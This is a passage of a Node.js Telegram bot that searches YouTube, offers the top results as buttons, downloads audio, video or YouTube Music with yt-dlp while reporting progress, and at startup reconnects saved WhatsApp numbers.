}


async function ytSearchDetail(videoId) {
  try {
    const url = `https://www.youtube.com/watch?v=${videoId}`;
    const info = await ytdl.getBasicInfo(url);

    return {
      title: info.videoDetails.title,
      videoId: info.videoDetails.videoId,
    };
  } catch (err) {
    console.error("YT Info Error:", err);
    return { title: "Unknown", videoId };
  }
}


function downloadWithProgress(url, output, onProgress) {
  return new Promise((resolve, reject) => {
    const ytdlp = spawn("yt-dlp", [
      "-f",
      "bestaudio/best",
      "--extract-audio",
      "--audio-format",
      "mp3",
      "-o",
      output,
      "--newline",
      url,
    ]);

    ytdlp.stdout.on("data", (data) => {
      const text = data.toString();
      const match = text.match(/(\d+\.\d)%/);
      if (match) onProgress(match[1]);
    });

    ytdlp.on("close", (code) => {
      if (code === 0) resolve(true);
      else reject("Download error code " + code);
    });
  });
}


bot.command("play", async (ctx) => {
  const query = ctx.message.text.split(" ").slice(1).join(" ");
  const replyOpts = { reply_to_message_id: ctx.message.message_id };

  if (!query)
    return ctx.reply("❌ Masukin judul, contoh:\n/play komang", replyOpts);

  const searching = await ctx.reply(`🔍 Searching *${query}* ...`, {
    parse_mode: "Markdown",
    ...replyOpts,
  });

  const result = await ytSearch(query);

  if (!result.videos.length)
    return ctx.reply("❌ Tidak ada hasil.", replyOpts);

  const top3 = result.videos.slice(0, 3);

  await ctx.telegram.editMessageText(
    ctx.chat.id,
    searching.message_id,
    undefined,
    "🎧 Pilih lagu yang mau didownload:",
    {
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: top3.map((v, i) => [
          Markup.button.callback(`${i + 1}. ${v.title}`, `select_${v.videoId}`),
        ]),
      },
    }
  );
});


bot.action(/select_(.*)/, async (ctx) => {
  const videoId = ctx.match[1];

  await ctx.answerCbQuery();

  const msg = await ctx.reply("⏳ Mengambil info video...");

  const info = await ytSearchDetail(videoId);

  await ctx.telegram.editMessageText(
    ctx.chat.id,
    msg.message_id,
    undefined,
    `🎵 *${info.title}*\nPilih jenis download:`,
    {
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [
          [Markup.button.callback("🎧 Audio (MP3)", `dl_audio_${videoId}`)],
          [Markup.button.callback("🎥 Video (MP4)", `dl_video_${videoId}`)],
          [Markup.button.callback("🎼 YouTube Music", `dl_music_${videoId}`)],
        ],
      },
    }
  );
});


bot.action(/dl_audio_(.*)/, async (ctx) => {
  const videoId = ctx.match[1];
  const url = `https://youtu.be/${videoId}`;
  const output = `audio_${Date.now()}.mp3`;

  await ctx.answerCbQuery();
  const progressMsg = await ctx.reply("⏳ Mulai download audio...");

  try {
    await downloadWithProgress(url, output, (p) => {
      ctx.telegram.editMessageText(
        ctx.chat.id,
        progressMsg.message_id,
        undefined,
        `🎧 Downloading audio...\n${p}%`
      );
    });

    await ctx.replyWithAudio(
      { source: output },
      { reply_to_message_id: ctx.update.callback_query.message.message_id }
    );

    fs.unlinkSync(output);
  } catch (err) {
    ctx.reply("❌ Error download audio.");
  }
});


bot.action(/dl_video_(.*)/, async (ctx) => {
  const videoId = ctx.match[1];
  const url = `https://youtu.be/${videoId}`;
  const output = `video_${Date.now()}.mp4`;

  await ctx.answerCbQuery();
  const progressMsg = await ctx.reply("⏳ Mulai download video...");

  const ytdlp = spawn("yt-dlp", ["-f", "best", "-o", output, "--newline", url]);

  ytdlp.stdout.on("data", (data) => {
    const text = data.toString();
    const match = text.match(/(\d+\.\d)%/);
    if (match) {
      ctx.telegram.editMessageText(
        ctx.chat.id,
        progressMsg.message_id,
        undefined,
        `🎥 Downloading video...\n${match[1]}%`
      );
    }
  });

  ytdlp.on("close", async (code) => {
    if (code === 0) {
      await ctx.replyWithVideo(
        { source: output },
        { reply_to_message_id: ctx.update.callback_query.message.message_id }
      );
      fs.unlinkSync(output);
    } else {
      ctx.reply("❌ Error download video.");
    }
  });
});


bot.action(/dl_music_(.*)/, async (ctx) => {
  const videoId = ctx.match[1];
  const url = `https://music.youtube.com/watch?v=${videoId}`;
  const output = `ymusic_${Date.now()}.mp3`;

  await ctx.answerCbQuery();
  const msg = await ctx.reply("🎼 Mengambil YouTube Music...");

  try {
    await downloadWithProgress(url, output, (p) => {
      ctx.telegram.editMessageText(
        ctx.chat.id,
        msg.message_id,
        undefined,
        `🎼 YT Music Download...\n${p}%`
      );
    });

    await ctx.replyWithAudio(
      { source: output },
      { reply_to_message_id: ctx.update.callback_query.message.message_id }
    );

    fs.unlinkSync(output);
  } catch (err) {
    ctx.reply("❌ Error mengambil YT Music.");
  }
});

bot.launch();
console.log("\x1b[31m%s\x1b[0m", "BOT BERJALAN....");

setTimeout(() => {
  const active = loadActive();
  if (!active.length) return;
  console.log(`[AUTO-RECONNECT] Mulai reconnect ${active.length} nomor...`);

  for (const num of active) {
    connectToWhatsApp(num, null, null).catch(() => {});
  }
}, 2000);